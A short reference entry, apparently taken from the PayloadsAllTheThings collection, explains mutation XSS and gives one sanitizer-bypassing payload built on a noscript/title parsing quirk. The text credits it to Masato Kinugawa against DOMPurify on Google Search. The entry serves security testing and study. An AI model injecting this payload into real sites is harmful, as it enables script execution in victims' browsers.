---
id: patt-xss-injection-mutated-xss
name: XSS Injection — Mutated XSS
description: Use browsers quirks to recreate some HTML tags.
tags: [web, payloadsallthethings, xss, script-injection]
stage: search
domain: [web]
phase: expert
source: payloadsallthethings:XSS Injection/README.md
---

## Mutated XSS

Use browsers quirks to recreate some HTML tags.

**Example**: Mutated XSS from Masato Kinugawa, used against [cure53/DOMPurify](https://github.com/cure53/DOMPurify) component on Google Search.

```javascript
<noscript><p title="</noscript><img src=x onerror=alert(1)>">
```
